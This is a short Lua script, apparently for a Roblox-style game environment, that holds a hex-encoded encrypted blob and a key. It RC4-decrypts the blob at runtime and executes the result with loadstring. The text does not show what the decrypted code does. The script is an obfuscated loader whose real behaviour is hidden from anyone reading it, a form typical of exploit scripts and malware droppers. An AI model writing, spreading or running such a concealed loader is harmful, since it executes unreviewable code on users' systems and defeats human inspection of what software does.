--[[ ⚓ El Capitan on top ]]
local k="121788acd4f4c8971c58de7e592375f6ed5289b92bf6bcdb6bd833a30e4f303f"
local d="0418edcf80bf54af3d9a8364d365386e8820389451ead1d4ee8bb9b6a8b3fa256e2abee5787b1c903d47948ebb05a00ee319b11a80e8f53758161f4358c4d282dc07b4cf648daa10a3d9fab24555ec302f3b38126fb6f8409b22a92f924adb6ba51b25a2d2d83e99bb6dca2e83cea442749b017efbd7f6d4702732ea488d266210f0c6f21876d6141b3c392eb5f76b07821ed2c3d8e4e21c4dcbbe922b1db214308a7ad09bf88824ff774a0b592aa4c9fe7f5fec6eefd71514248e56fd479b3a130b2f5762ad5de5519498135370b45eb2d51f02c4adb4bb2221a24567174908af47569d2f333a6dc8b11863a44935bc88eafff671d510526a46879d23b7086041e80c8e244def11f2a5fedb14f164c738023e4927e842206dccc3130de13063dcf8eb4b40c52d77f340ae381c553464eb8a044f11a346ff8ad74f4312989aae281211a1673965a432fed8e8a9f02a2d6b1d0cec27e540e91e7bd1629784280db45671aaa83b01ad8f9a45a7a9c495192f9db6fbd47e195a3e6d0f86cd6e10498d8b4e7e7485106c96a97c2168832257427dcdccec114a71f4d37684e4c123d5834cd6fb96ce461e2dd15bcced89d576137bae13905b0c53a0e111595ebb4101603537509b092b7ff15839dc2fec08bd6911704c9d9aabbd1cc9aa3154bc777dd47c58"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
